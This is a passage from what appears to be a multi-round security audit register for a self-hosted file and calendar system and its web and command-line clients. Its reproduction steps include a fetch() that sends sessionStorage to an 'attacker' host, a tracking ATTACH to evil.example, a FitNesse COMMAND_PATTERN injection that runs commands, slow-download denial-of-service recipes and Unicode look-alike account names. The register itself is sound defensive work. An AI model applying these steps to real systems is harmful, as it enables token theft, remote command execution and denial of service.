- Reproduction: Download or preview a chamber file, then let the session expire or answer 401: the decrypted file stays in OPFS rune-downloads.
- To close it: Run forgetDownloads in sessionEnded() and on pagehide; sweep rune-downloads at start when there is no session

### WEB-2: Calendar export and re-export pass a peer's unknown iCalendar lines through unchanged (ATTACH, URL, VALARM with ACTION)

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: hostile Member needed). code: calendar.ts still keeps and exports the unknown lines; not re-reported
- Scope: Rune
- Relevance: Accept: needs a hostile Member writing the entry
- Where: eds-quarkus/src/main/webui/src/features/calendar.ts (parseEvent, export)
- Reproduction: An entry whose ICS holds ATTACH:https://evil.example/track.png and a VALARM with ACTION:PROCEDURE is exported unchanged.
- To close it: Allow-list properties on parse/export; drop nested components and ATTACH, URL, ACTION

### WEB-3: Session token (and the status keys of other stones) in web storage, readable by any script of the origin

- Severity: Low; CONFIRMED
- Status: Open. code: session.ts still stores the token in sessionStorage; round-3 rune: known
- Scope: Rune
- Relevance: Accept: needs a script injection into Rune, none is known; defence in depth
- Where: eds-quarkus/src/main/webui/src/session.ts (sessionStorage eds.session)
- Reproduction: Set sessionStorage eds.session from outside and Rune starts logged in as that Member.
- To close it: Keep the token in memory (or an HttpOnly cookie); clear rune.stones.* on logout

### WEB-4 / R2-HTTP-10: CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything

- Severity: Low; CONFIRMED
- Status: Open. code: connect-src 'self' https: http://localhost:* http://127.0.0.1:*, no Trusted Types, no COOP; R2-HTTP-10 re-reported it as an owner question
- Scope: Rune
- Relevance: Owner decision: question: CSP connect-src https: of Rune, HSTS includeSubDomains/preload? Now: connect-src https:
- Where: eds-quarkus/src/main/resources/application.properties (CSP header)
- Reproduction: An injected script can fetch('https://attacker/', {method:'POST', body: sessionStorage...}).
- To close it: Trusted Types, a user-set connect origin for the Stones window instead of https:, COOP same-origin
- Owner decision: Rune CSP connect-src https:; HSTS includeSubDomains/preload

### CLI-2: Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear

- Severity: Medium; CONFIRMED
- Status: Partly (002936da, 07b4599e); rest: T2-1. round-2 partly broken: R2-OPS-7 (TOLK_ALLOW_HTTP leaks into the agent), R2-OPS-12 (*.localhost as loopback), fixed 07b4599e, held rounds 3 and 4; topic-2 parked: plain http to a non-loopback stone goes through the environment's proxy
- Scope: Tolk
- Relevance: Owner decision: left: T2-1 (proxy of the environment for plain-http stones); a Tolk question
- Where: eds-cli/internal/commands/stones.go normaliseURL, secureurl, agent
- Reproduction: tolk register stone x --url http://203.0.113.9 was accepted silently; the next login sent the passphrase in clear.
- To close it: Nothing more if the chain holds; decide the proxy for plain-http stones
- Owner decision: Tolk ProxyFromEnvironment for plain-http stones (no proxy, or leave); TOLK_ALLOW_HTTP naming

### CLI-5: Container passphrase has no strength rule, and TOLK_KDF_ITERATIONS lowers the KDF cost in the release binary

- Severity: Low; CONFIRMED
- Status: Partly (002936da); rest: AUTHZ4-6. round-2 held (KDF floor 600k, strength rule); round-4 OPS4-6 (with AUTHZ4-6): Tolk's estimator port uses Go's Unicode 15 tables and accepts container passphrases the stone refuses; separators pass in Tolk too (BLACKBOX4-2)
- Scope: Tolk
- Relevance: Accept: left: AUTHZ4-6, Tolk's estimator port on Unicode 16 marks; tooling only
- Where: eds-cli/internal/commands/container.go, Tolk's estimator port
- Reproduction: A short container passphrase was accepted, and TOLK_KDF_ITERATIONS lowered the PBKDF2 cost of the release binary.
- To close it: One estimate of fixed Unicode data shared by the stone and Tolk (OPS4-6)
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c (F2; combined tree RED)

### CLI-6: Tolk agent has no peer check; same-user processes get sessions and E2E account keys

- Severity: Info; SUSPECTED
- Status: Partly (002936da); rest: see details. peer check, private socket and non-dumpable agent are in; a process of the same user can still use the agent (ssh-agent model); rounds 2-4 ops list CLI-6 as known open
- Scope: Tolk
- Relevance: Accept: left: same-user processes use the agent (ssh-agent model), a documented limit; tooling only
- Where: eds-cli/internal/agent/agent.go, socket.go
- Reproduction: A process of the same user talks to the agent socket and gets sessions and account keys.
- To close it: Document the trust boundary (same user is trusted) or accept it

### OPS-2: eds.sh and container-store.sh do not check the ownership or mode of what they use in /tmp

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: operations, parked). code: container-store.sh still does mkdir -p "${XDG_RUNTIME_DIR:-/tmp}/eds-containers-$(id -u)" without owner or mode check; round-4 ops: known open
- Scope: Ops
- Relevance: Accept: developer scripts on a shared host; operations not yet discussed
- Where: accessories/podman/container-store.sh, eds.sh
- Reproduction: Pre-create /tmp/eds-containers-<victim uid> with mode 777; Podman's runroot then lives in it.
- To close it: install -d -m 700 and verify owner and mode, or fall back to a project directory

### OPS-3 / R6-BBOX-13: eds.sh creates the logs directory and log files readable by other users; eds.env mode is neither set nor checked

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: operations, parked). code: eds.sh still does mkdir -p "${logsDir}" without umask; round-4 ops: logs 0775 with 0644 files
- Scope: Ops
- Relevance: Accept: file modes of the scripts; operations not yet discussed
- Where: eds.sh (logs directory), accessories/podman/logs
- Reproduction: Another local user reads the logs directory and eds.env.
- To close it: umask 077 for the logs, warn when eds.env is not 600, chmod in RUNNING.md
- Re-found in round 6 (R6-BBOX-13): the same (eds.sh :848 `mkdir` without umask; accessories/podman/logs 775 / 644; the stone script already uses umask 077, stone :1320); the port 8443 published without a certificate is a developer-only note

### OPS-4 / R6-CRYPTO-16 / R6-BBOX-15: Container hardening is minimal (default capabilities, writable root file system, writable jar, unpinned base image, no process-level flags)

- Severity: Low; SUSPECTED
- Status: Accepted (small groups: operations, parked). code: Containerfile still has chown -R eds:eds /app and a base image by tag; round-4 ops confirmed the jar is writable (touch /app/eds.jar)
- Scope: Ops
- Relevance: Accept: container hardening; operations not yet discussed
- Where: accessories/podman/Containerfile
- Reproduction: Inside the container the runtime user can rewrite /app/eds.jar.
- To close it: Jar root-owned 444, --cap-drop=ALL, no-new-privileges, read-only root, base image pinned by digest
- Re-found in round 6 (R6-CRYPTO-16): container and database link hardening not visible; the same row (also R5-BBOX-11, Open)
- Re-found in round 6 (R6-BBOX-15): the same; the podman console log is unbounded (a small extra)

### OPS-5 / R2-OPS-8 / R5-BBOX-6 / R5-BBOX-7: Supply chain gaps: no Go vulnerability scan, no Maven wrapper checksum, unverified Node download, CI actions not pinned

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: build tooling only). code: build.yml still has permissions: commented and actions by tag (@v4, @v0, @v6); round-4 ops: govulncheck finds 11 reachable standard-library advisories with go1.26.8, no Go scan or toolchain pin
- Scope: Ops
- Relevance: Accept: build and CI tooling only
- Where: .github/workflows/build.yml, eds-cli/go.mod, mvnw
- Reproduction: n/a (configuration review): CI and build use unpinned actions and no Go scan.
- To close it: permissions contents: read, actions pinned by SHA, govulncheck and a toolchain line, wrapper checksum, verified Node archive
- Fix reviewed on iteration/round-2: 770ae229 (unused grype suppressions named, partial; F4; combined tree RED)
- Re-found in round 5 (R5-BBOX-6, R5-BBOX-7): R5-BBOX-6 (the reviewer rates it Medium for the CLI binaries): `eds.sh sbomChecks` and `.github/workflows/build.yml` scan Maven, Rune's npm and the two container images, not the Go module; `eds-cli/go.mod` has `go 1.26.0` and no `toolchain` line and `eds-cli/build.sh` uses whichever `go` is installed; `go version -m` of the built `tolk-2.0-SNAPSHOT-linux-amd64` says go1.26.8; `syft scan dir:eds-cli` and `grype` give 75 advisories (10 Critical, 45 High, 20 Medium), all `stdlib go1.26.8`, fixed in 1.26.9 (the stone's jar SBOM of 179 components is clean). R5-BBOX-7: actions by tag (`checkout@v4`, `download-syft@v0`, `download-grype@v6`), no `permissions:` block, the Node tarball of eds.sh:621 without a checksum, the base image by tag with `apk upgrade`. Note: the Go finding concerns the shipped client binaries and the SBOM gate of the release, not only tooling; a `toolchain go1.26.9` line and grype on the Go SBOM in `sbomChecks` and CI is cheap, so the owner may move it to Fix if cheap. The row stays Accept until then.

### OPS-6: Failed logins, locks and busy answers leave no audit trail

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: operations, parked). code: no log of a refused credential check or a lock in AuthAttempts/LoginDelay (only an aggregate busy WARN in PassphraseLimit); rounds 3 and 4 ops: known open
- Scope: Backend
- Relevance: Accept: an audit log helps an operator who reads logs; operations not yet discussed
- Where: services/CommonService.runRequest, managers/AuthAttempts.java, LoginDelay.java
- Reproduction: A refused login is logged only as INFO "completed in N ms", with no name, source or result.
- To close it: Log outcome, hashed account, source and lock state of every refused credential check at WARN, rate-limited

### OPS-7: Documentation versus reality

- Severity: Info; CONFIRMED
- Status: Open. Not verified in detail: round-4 ops lists OPS-7 in general as known open; the three RUNNING.md points were not re-checked line by line
- Scope: Docs
- Relevance: Fix if cheap: update RUNNING.md
- Where: RUNNING.md
- Reproduction: RUNNING.md said passphrases are never taken from a flag or environment variable while the invitation link and TOLK_KDF_ITERATIONS were.
- To close it: Add the points to RUNNING.md (lock off by default, proxy rate limit, claim) or fix the behaviour

### R2-AUTHZ-7: Account names with no-break spaces are accepted, so a look-alike of any account can be made (INPUT-1 fix incomplete)

- Severity: Low; CONFIRMED; caused by b4007a18
- Status: Partly (1d4bc290); rest: AUTHZ4-7. round-3 authz/blackbox re-attack: partly, spaces closed but invisible marks and variation selectors remain: AUTHZ3-2 (same as BLACKBOX3-2)
- Scope: Backend
- Relevance: Fix if cheap: left: AUTHZ4-7; fix there
- Where: eds-api/.../requests/AbstractRequest.java (checkName, normalisedName, isForbiddenInName)
- Reproduction: inviteMember with newAccountName 'alice' plus U+00A0 (or U+2007, U+202F, an inner NBSP) next to an existing 'alice': accepted.
- To close it: Refuse or strip all Character.isSpaceChar code points at the ends and every space but U+0020 inside; consider NFKC.
- Owner decision: NFKC / allow-list and skeleton rule for account names (the owner backlog: account names)

### R2-HTTP-1: One Member takes every database connection with slow content uploads, and the whole stone stops answering

- Severity: High; CONFIRMED
- Status: Partly (974b6000, 996f91e0); rest: R5-DATA-3. round 5 (R5-DATA-3, PoC data/tL.py): the upload no longer holds a connection while its body arrives, but it holds the content rows FOR UPDATE for the whole transfer, and the requests which wait for them (copy, move, delete, replace) each hold a pooled connection with no lock timeout: logins answer 594 and /status 500 for as long as the upload runs
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service by one Member or by accident, no data loss; closes with R5-DATA-3 (a lock timeout and a place for copy and move), in the topic 'Simple source-independent limits on slow bodies and downloads'
- Where: eds-core/.../services/DataService.java (uploadContent, putThumbnail); ShareBean.java (StreamTransaction); DataDao.java:157-180 (lockContentWithThumbnails)
- Reproduction: See R5-DATA-3: one upload at 40 KB/s plus 34 copyData of the same object; PoC data/tL.py.
- To close it: See R5-DATA-3.

### R2-HTTP-2: Slow-reading downloads still lock every other download out of the stone (AVAIL-1 fix bypassable)

- Severity: Medium; CONFIRMED; caused by 95e790fe
- Status: Partly (974b6000); rest: HTTP4-4. round-3 http re-attack: broken from another angle (never-reading client reconnecting every 58 s keeps all places): HTTP3-2
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of downloads by Members, no data loss; rest (HTTP4-4) closes with the topic 'Simple source-independent limits on slow bodies and downloads'
- Where: eds-core/.../stream/ContentStreamer.java, WriteDeadline.java, StreamLimit.java
- Reproduction: Three Members open 6+6+4 downloads of a large object and read 128 KiB every 5 s: all 16 stone places stay taken and any new download gets 503.
- To close it: Minimum throughput per download and a total deadline, places per source as well as per Member.
- Owner decision: stream pace floor 32 KiB/s and fair shares best effort (the owner backlog)

### R2-HTTP-5 / R2-RUNE-3: API security headers (no-store, nosniff, CSP, X-Frame-Options) are skipped for non-normalised paths and for any request with an Upgrade header

- Severity: Low; CONFIRMED
- Status: Partly (ef6b0461, 689ffe17); rest: R5-HTTP-7. round 5 (R5-HTTP-7, PoC http/): `/api/v1/%2e%2e/x` gives the HTTP layer's HTML "Resource not found" page without the API headers: the raw path starts with /api/v1/ but the answer is made before the filter of ApiHeaders runs; the other forms (`//api/v1`, `/./api/v1`, `/%61pi/v1`, any Upgrade header but the socket's) hold
- Scope: Backend
- Relevance: Fix if cheap: a 404 page without nosniff and no-store carries nothing of the API; put the API headers on every `/api` path before routing (see R5-HTTP-7)
- Where: eds-quarkus/.../ApiHeaders.java (a filter at priority 1500)
- Reproduction: See R5-HTTP-7: `GET /api/v1/%2e%2e/x` and look at the headers; PoC http/.
- To close it: See R5-HTTP-7.

### R2-HTTP-6: Many sources holding one pre-AUTH WebSocket place each keep every real user out of the live channel

- Severity: Low; CONFIRMED; caused by 29a3af17
- Status: Partly (5c45a011); rest: see details. round-3 http re-attack: partly held, the hold attack fails but a churn flood from 256 sources still evicts some real AUTHs (no later id); round-3 blackbox: held; round-4 not re-run
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of the live channel by many outside sources, no data loss; with the topic 'Simple source-independent limits on slow bodies and downloads': stone-wide cap and deadline instead of per-source shares
- Where: eds-core/.../socket/PreAuthSlots.java (eviction rule); SocketHub.java
- Reproduction: From 256 addresses keep one WebSocket open without AUTH each and reopen every 4 s: a real user's socket is closed 'Too many connections wait for AUTH'.
- To close it: Take AUTH in the upgrade request, or evict the oldest waiting connection globally when full; key IPv6 sources wider.

### R2-HTTP-7 / R5-BBOX-2 / R6-BBOX-3: Readiness says 'EDS is ready' while the stone is locked

- Severity: Low; CONFIRMED
- Status: Open. round-3 http: owner question, not re-reported; the owner backlog lists it undecided
- Scope: Backend
- Relevance: Owner decision: question: report not ready while the stone is locked? Now: ready
- Where: eds-core/.../EDSHealthCheck.java (settings.isReady only); RUNNING.md readiness
- Reproduction: Start a stone with accounts and no MasterKey source; GET /q/health on the management port answers UP 'EDS is ready' while requests answer 'EDS is locked'.
- To close it: Report DOWN (or a separate locked check) while the MasterKey is not loaded.
- Owner decision: readiness (health) while the stone is locked: report not ready?
- Re-found in round 5 (R5-BBOX-2): PoC blackbox/ (pg2.log): a stone started with no source, an unreadable one or the wrong key ("doesn't match the stored key check value, EDS is locked") answers every user request 591 while `/q/health/ready` says UP; the Containerfile HEALTHCHECK comment says UP only when both the database and EDS are ready, and `eds.sh status` and `stone waitForStone` use it. Reviewer: a separate health check "MasterKey" (UP or DOWN with the reason, which doesn't fail readiness when a restart is not wanted), and `stone start`, `eds.sh status` and the Containerfile text say "unlocked" explicitly.
- Re-found in round 6 (R6-BBOX-3): readiness: `EDSHealthCheck` uses `settings.isReady` only, so a locked stone reports ready / UP (the row's question); the reviewer rated it Medium
- Also (R6-BBOX-3b, reviewer: Medium for an `https:` source, Low for a file; regression check: independent): the MasterKey source is read once at the start and never retried. `DatabaseStartup.attempt :176` calls `loadMasterKey` once, in the READY branch; `retry()` (:140-146) runs only while the state is WAITING; nothing retries a failed source, so a transient failure at boot (a kill-switch server not yet reachable, a late network after a power cut) is permanent until a person runs `masterkey load` or restarts, while the stone reports UP. Would be confirmed by: `EDS_MASTERKEY_URL=https://unreachable`, then bring it back: nothing reads it, `stone status` says UP. To close it: a scheduled retry of the configured source while locked (the interval of the database retry), together with the readiness change of this row. Not run

### R2-DATA-8 / R6-CRYPTO-17: One row which fails (seal or AAD) stops the MasterKey replacement for good

- Severity: Low; CONFIRMED; caused by b6fbd159
- Status: Accepted. round-3 crypto: 'as decided', data: 'changed as designed' (bad rows named, others sealed, no take-over until repaired, documented); one bad row still holds it off
- Scope: Backend
- Relevance: Accept: a failing row needs a damaged database; the take-over waits and names the row
- Where: eds-core/.../managers/MasterKeyRotationManager.java (rewrap, stale)
- Reproduction: Damage one trustee row's binding during a replacement: the job stops with 'Tag mismatch' every minute and never finishes.
- To close it: Count and log failing rows, set them aside and let the operator finish knowingly; do not loop.
- Re-found in round 6 (R6-CRYPTO-17): the same: one stuck row keeps the flip away and the old key loaded (documented)

### R2-DATA-12 / R6-CRYPTO-14: EDS_RESEAL_ON_START reseals at every start while it is set

- Severity: Info; SUSPECTED; caused by f9ed7aa8
- Status: Open. round-3 and round-4 data: unchanged, not reported again; code at feature/refactor: RowResealer.requested() has no one-shot guard
- Scope: Backend
- Relevance: Fix if cheap: a left-set flag would reseal what a database writer changed; make EDS_RESEAL_ON_START one-shot (a value naming the start, refused a second time)
- Where: eds-core/.../ManagementBean.java (loadMasterKey); model/RowResealer.java (requested)
- Reproduction: Leave EDS_RESEAL_ON_START set in the deployment, change rows with SQL, wait for a restart: the changes are resealed with only WARN lines.
- To close it: Require a value naming the start (nonce stored in a sealed setting after use), refuse to run twice with the same value.
- Re-found in round 6 (R6-CRYPTO-14): the same: `RowResealer` stays armed while the variable stays set

### R2-OPS-2: eds.sh fitnesse start runs FitNesse on every interface without authentication, which allows remote command execution as the developer

- Severity: Medium; CONFIRMED
- Status: Partly (f4b07f46); rest: OPS4-5. round-3 ops re-attack: mostly held (-lh, login for edit/test), partly broken: replace responder writes without auth (OPS3-2); round-4 ops: OPS-2 held
- Scope: Ops
- Relevance: Accept: left: OPS4-5 (FitNesse saveAccount); developer tooling only
- Where: eds.sh (fitnesse start: java -jar fitnesse-standalone.jar -p); RUNNING.md FitNesse section
- Reproduction: From the LAN save a FitNesse page defining COMMAND_PATTERN, mark it a test and GET ?test: the command runs as the developer.
- To close it: Bind to loopback, require authentication, prefer command mode for suites, warn in RUNNING.md.

### R2-OPS-11: The docs and texts disagree with the code on the claim code, the database and the MasterKey

- Severity: Info; CONFIRMED; caused by 04298471; 69635fff; b6fbd159; a847470b
- Status: Partly (9d98cab1, c9d08bc1, 9a5abdd2); rest: see details. no re-attack in rounds 3/4; code at feature/refactor: template, README, Tolk text, 'never changed' fixed, but ClaimCode.java banner still says 'kept in memory only' while it goes to eds.log; no later id
- Scope: Docs
- Relevance: Fix if cheap: update the texts; the claim banner in ClaimCode.java (Backend) says 'kept in memory only' while it goes to eds.log
- Where: eds-core/.../managers/ClaimCode.java (banner); podman/stone (template); RUNNING.md; release/README.txt; Tolk account.go
- Reproduction: Compare the claim banner in eds.log ('kept in memory only'), the stone settings template, RUNNING.md Network Exposure, release README and Tolk's 'nobody can recover it' with the code.
- To close it: Update the texts; say the claim code is in the log file and point it out in log shipping notes.

### AUTHZ3-2 / BLACKBOX3-2: Account names with invisible combining marks and variation selectors are accepted: pixel-identical look-alikes of any account (AUTHZ-7 fix incomplete)

- Severity: Low; CONFIRMED
- Status: Partly (c03b7113, 469d6148); rest: AUTHZ4-7, BLACKBOX4-6. round-4 re-attack: partly, listed code points refused but U+2D7F, U+1BC9D and alternating mark stacks remain (AUTHZ4-7)
- Scope: Backend
- Relevance: Fix if cheap: left: AUTHZ4-7 and BLACKBOX4-6; fix there
- Where: eds-api/.../requests/AbstractRequest.java (isPlainAccountName, isForbiddenInName)
- Reproduction: Rename the own account to alice+U+FE0E (or invite alic+U+034F+e); the stone accepts it and the member list shows two names rendering as alice.
- To close it: Refuse every Default_Ignorable_Code_Point and marks without a visible base, or keep a UTS #39 skeleton and refuse colliding names
- Owner decision: account names allow-list and skeleton (+ allowed? i/I/l/1 merges, NFKC for others)
- Fix reviewed on iteration/round-2: ed39641d, d6e6f09e, 22649cb9 (F2 review: AUTHZ4-7 code points refused; look-alikes F2-5 remain)

### HTTP3-2: Three Members keep every stream place with downloads they never read, renewed each minute

- Severity: Medium; CONFIRMED; caused by 974b6000
- Status: Partly (3e24b752); rest: HTTP4-4. round-4 re-attack: partly, from one source the fair share revokes but spread over 16 sources the victim gets 503 (HTTP4-4, same as BLACKBOX4-1)
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of downloads by Members, no data loss; rest (HTTP4-4) closes with the topic 'Simple source-independent limits on slow bodies and downloads'
- Where: eds-core/.../stream/StreamLimit.java, ContentStreamer.java, RateFloor.java; DataService.java
- Reproduction: Three Members open 6+6+4 downloads of a large object without reading, close and re-ask every 58 s; the Stone Administrator gets 503 on every download.
- To close it: Count places per source and Member with history, a short first-byte grace, and a queue for freed places
- Owner decision: fair shares of stream places are best effort (many accounts and addresses still win)
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: HTTP4-4/BLACKBOX4-1 held, admin 200 6/6 from 16 sources)

### HTTP3-4: The login and every other passphrase request don't tell in the contract that they answer 503 SERVICE_BUSY

- Severity: Info; CONFIRMED; caused by 55baa707
- Status: Partly (67a1c5f3); rest: HTTP4-7. round-4 re-attack: held for the text of /members/login; the HTTP statuses and the budget case are HTTP4-7
- Scope: Backend
- Relevance: Fix if cheap: left: HTTP4-7; fix there
- Where: eds-core/.../services/openapi/ReturnCodeCauses.java, OperationDocumenter.java; openapi.json
- Reproduction: Send 30 parallel wrong logins for one name from one address; 22 are answered 503 although /members/login lists no 503 in openapi.json.
- To close it: Add SERVICE_BUSY to every operation that checks a passphrase and name the login delay in its cause
- Owner decision: 503 for the login delay refusal; per-source brute-force lock
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: HTTP4-7 contract held)

### DATA3-1: An upload deadlocks with the deletion of its Circle; on H2 an upload makes the deletion fail

- Severity: Low; CONFIRMED; caused by 00ae132a
- Status: Partly (d106c886); rest: DATA4-1. round-4 re-attack: held for the upload, broken for the neighbouring rotation end (DATA4-1); the fix itself caused DATA4-2 and DATA4-3
- Scope: Backend
- Relevance: Fix if cheap: left: DATA4-1; fix there
- Where: eds-core/.../managers/UploadDataManager.java; AbstractManager.java (confirmTrustee); ProcessCircleManager.java (deleteCircle)
- Reproduction: Bob streams a slow PUT /data/{id}/content; Alice deletes the Circle 2 s later; PostgreSQL reports deadlock 40P01 (H2 refuses the delete).
- To close it: Take locks in one order: delete locks the content rows before Trustee rows, or the upload holds its Trustee row first
- Owner decision: delete of a Circle answered busy while writes are in flight, or mark the Circle as being deleted?
- Fix reviewed on iteration/round-2: 58710626 (F3 review: DATA4-1 closed)

### RUNE3-5: The account recovery code goes to the system clipboard with Copy and is never cleared; selecting it on open may fill the primary selection

- Severity: Low; SUSPECTED; caused by c9d08bc1
- Status: Partly (bc4f9a69); rest: AUTHZ4-8. round-4 re-attack: PARTLY, dialogs clear on close and no preselect, but the timer fails without focus and other secrets are not covered (RUNE4-3, also AUTHZ4-8)
- Scope: Rune
- Relevance: Fix if cheap: left: AUTHZ4-8; fix there
- Where: eds-quarkus/src/main/webui/src/components/recovery-code-dialog.ts; keys-dialog.ts
- Reproduction: Press Copy in the recovery-code dialog and close it; the code stays in the clipboard and its history.
- To close it: Prefer print/download; clear the clipboard on close if it still holds the code; don't preselect the field
- Fix reviewed on iteration/round-2: d0b7ecbd, b211b314 (F4 review: F4-5 overwrite/pagehide gaps remain)

### OPS3-2: FitNesse's replace responder writes pages without authentication despite the secure-write marks; COMMAND_PATTERN injection survives the lock-down

- Severity: Low; CONFIRMED; caused by f4b07f46 (partial)
- Status: Partly (e96ce24a); rest: OPS4-5. round-4 re-attack: held for page writers (replace etc. 404), partly: saveAccount still writes without login (OPS4-5)
- Scope: Ops
- Relevance: Accept: left: OPS4-5; developer tooling only
- Where: eds.sh (fitnesse start); eds-testing/FitNesseRoot properties; RUNNING.md
- Reproduction: With FitNesse started as eds.sh does, GET /EDS?responder=replace&replacementString=<!define COMMAND_PATTERN ...> without credentials; the page is changed (200).
- To close it: Run suites in command mode, disable or gate every state-changing responder, add CSRF protection, document loopback-only use
- Owner decision: FitNesse guard needs javac+jar at start; which responders to remove
- Fix reviewed on iteration/round-2: d9235b94, 5c81a19e (F4 review: all 53 writers 404/401; CSRF with a logged-in browser remains F4-2)

### BLACKBOX3-5: The passphrase floor counts invisible characters and lets keyboard zig-zags through

- Severity: Low; CONFIRMED
- Status: Partly (443e12de); rest: AUTHZ4-5. round-4 re-attack: partly, invisible characters and zig-zags refused, separators and doubled parts with a separator pass (BLACKBOX4-2, same as AUTHZ4-5)
- Scope: Backend
- Relevance: Fix if cheap: left: AUTHZ4-5; fix there
- Where: eds-core/.../jce/EntropyVerifier.java; RUNNING.md (passphrase floor)
- Reproduction: createMember with password interleaved with CGJ, or 1q2w3e4r5t6y7u8i9o0p, is accepted.
- To close it: Drop Cf/Mn/default-ignorable and NFKC-fold before measuring; detect two-row keyboard walks or check a breach list
- Owner decision: passphrase estimator false refusals near the floors, dense scripts cost
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c (F2 review: separators held; F2-1 alphabet regression and F2-4 counters remain)

### BLACKBOX3-7: The claim of a fresh stone accepts a world-readable system file (e.g. /etc/os-release) as its MasterKey source

- Severity: Low; CONFIRMED
- Status: Partly (69da6e0b); rest: BLACKBOX4-3. round-4 re-attack: held for /etc/os-release, /etc/passwd, 0644 copies; broken for /proc/self/environ (BLACKBOX4-3)
- Scope: Backend
- Relevance: Accept: left: BLACKBOX4-3; only the operator with the claim code names the source
- Where: eds-core/.../managers/MasterKeyManager.java (claim path); jce/MasterKeyFileMode.java
- Reproduction: On a fresh stone with a claim code, POST /masterKey with url file:///etc/os-release; answered 200 MasterKey unlocked.
- To close it: Refuse a request-named file: source readable by group or others, and/or low-entropy text sources
- Owner decision: pseudo-filesystem/ownership refusals also for the starting source; exposed starting file only warns
- Fix reviewed on iteration/round-2: 42796025 (F3 review: /proc/self/environ link refused)

### AUTHZ4-2: A WRITE Member adds calendar entries for other people and room-wide days off: the stone checks only the kind, Rune places every entry by the people named in it

- Severity: Medium; CONFIRMED; caused by independent (calendar permissions of round 2)
- Status: Accepted (small groups: needs a hostile Member writing entries by hand). round-4 fix only on iteration/round-2 (57d7c494, 217864b7); feature/refactor Rune still places an event by its For list
- Scope: Rune
- Relevance: Accept: needs a Member crafting entries outside Rune's form; Rune shows them, the stone checks the kind
- Where: webui/src/features/calendar-kinds.ts; components/calendar-pane.ts:861-917; FeatureManager.java:389-395
- Reproduction: bob (WRITE) posts a calendar entry of kind event whose ICS names X-EDS-FOR alice,carol and X-EDS-DAY off: 200, shown in their columns and as a room day off.
- To close it: In Rune and Tolk show an event only in its author's column without day off (or expose a plain for-others flag to the stone)
- Fix reviewed on iteration/round-2: 57d7c494, 217864b7 (F3 review: held; reminders gap F3-3 fixed by 217864b7)

### AUTHZ4-3 / R6-AUTHZ-5: Invitation acceptance through any endpoint but updateMember skips all field validation: bidi/NUL display names, unchecked public keys, oversized vaults

- Severity: Low; CONFIRMED; caused by c03b7113
- Status: Open (parked fix). code at feature/refactor: ProcessMemberManager:124 still processes INVITATION for any action; fix only on iteration/round-2
- Scope: Backend
- Relevance: Fix if cheap: an invitee stores unchecked fields; accept INVITATION only with UPDATE in ProcessMemberRequest.validate
- Where: ProcessMemberManager.java:124-130; eds-api/.../requests/ProcessMemberRequest.java:404-441
- Reproduction: POST /members/login (or logout, invalidate) with credentialType INVITATION, a bidi/NUL display name, publicKey <script> and a 70000-byte vault: 200 and stored as given.
- To close it: Accept INVITATION only with UPDATE in ProcessMemberRequest.validate, or validate every INVITATION request as an update
- Fix reviewed on iteration/round-2: ed39641d (F2 review: held, other endpoints 406)
- Re-found in round 6 (R6-AUTHZ-5): the same flaw (`ProcessMemberRequest.validate :426-432` validates only the action UPDATE; the INVITATION branch of `perform :125-130` skips it)

### AUTHZ4-4 / R6-AUTHZ-10: A name given with a Unicode space takes a fresh turn of the login delay, then waits for the account's turn while holding a passphrase place

- Severity: Low; CONFIRMED; caused by independent (placeFor of d106c886 kept the second admission inside the place)
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (ed39641d); the delay key is still String.trim based at feature/refactor
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of logins by an outsider, no data loss; key the login delay by the normalised lookup form
- Where: AbstractManager.java:251-255, 1374-1385; LoginDelay.java:299-301
- Reproduction: Make alice's delay long, then send logins for alice+NBSP from the same source: each holds a passphrase place ~4.8 s and the admin's right login gets 503 busy.
- To close it: Key the delay by the normalised lookup form, or admit the stored name before taking the place
- Fix reviewed on iteration/round-2: ed39641d (F2 review: held by reading)
- Re-found in round 6 (R6-AUTHZ-10): the same flaw (`AbstractManager :253-254` `trim(name)` against `foldedName :1334-1336` `String.trim`; the second `admit(entity.getName())` at :1379 runs while a passphrase place is held)

### AUTHZ4-5 / BLACKBOX4-2 / R6-CRYPTO-13: The passphrase estimator is defeated by one separator between the symbols: "q w e r t y u i o p", "p a s s w o r d 1" pass the 64-bit floor

- Severity: Medium; CONFIRMED; caused by independent (bypasses the keyboard-walk pricing of 443e12de)
- Status: Open (parked fix). round-4 fix only on iteration/round-2 (14d3e6b6, e6ea413c)
- Scope: Backend
- Relevance: Fix if cheap: a weak passphrase which passes the floor weakens the offline protection against a database reader; estimate also with a recurring separator removed and take the minimum (Tolk's port follows, Tolk scope)
- Where: eds-core/.../jce/EntropyVerifier.java:336-448; eds-cli/internal/strength/strength.go:227-281
- Reproduction: createMember with passphrase "1 2 3 4 5 6 7 8 9" or "p a s s w o r d 1": 200 (92 and 75 bits estimated).
- To close it: Also estimate with a recurring separator removed and NFKC/marks folded, take the minimum; keep the Go port in step with shared vectors
- Fix reviewed on iteration/round-2: 14d3e6b6, e6ea413c (F2 review: held for the round-4 vectors; regression F2-1 and gap F2-4 fixed by e6ea413c)
- Re-found in round 6 (R6-CRYPTO-13): the estimator rates random words by characters while the MasterKey message (`AbstractManager :773, :790`) recommends "several random words"; the wording of that message is the extra (neighbours: CRYPTO-1, DOC5-3)

### AUTHZ4-6 / OPS4-6: Tolk's estimator port and the stone disagree on marks added in Unicode 16

- Severity: Low; CONFIRMED
- Status: Accepted (small groups: tooling only, exotic marks). round-4 fix only on iteration/round-2 (14d3e6b6, fixed Unicode table)
- Scope: Tolk
- Relevance: Accept: Tolk's port only, exotic Unicode 16 marks; tooling only
- Where: EntropyVerifier.java:722-737; eds-cli/internal/strength/strength.go:586-611
- Reproduction: kqzvmxjwbtrfh with U+10D69 after each letter: Java 61.11 bits (refused), Go 152.31 bits (accepted).
